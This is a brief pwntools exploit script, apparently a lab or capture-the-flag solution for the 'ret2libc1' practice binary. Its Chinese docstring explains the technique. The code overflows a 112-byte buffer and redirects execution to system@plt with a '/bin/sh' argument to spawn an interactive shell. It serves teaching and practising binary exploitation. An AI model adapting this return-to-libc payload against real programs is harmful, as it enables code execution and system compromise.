#!/usr/bin/env python3
"""
实验 2A - ret2libc1
原理：程序 PLT 中有 system，数据段中有 "/bin/sh"，直接构造
      system("/bin/sh")，中间补一个假返回地址。
保护：No canary / NX enabled / No PIE
偏移：112 字节
"""
from pwn import *
from common import binary

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

BINSH = 0x08048720
SYSTEM_PLT = 0x08048460


def main():
    io = process(binary("ret2libc1"))
    payload = flat([b"a" * 112, p32(SYSTEM_PLT), b"b" * 4, p32(BINSH)])
    io.sendline(payload)
    io.interactive()


if __name__ == "__main__":
    main()
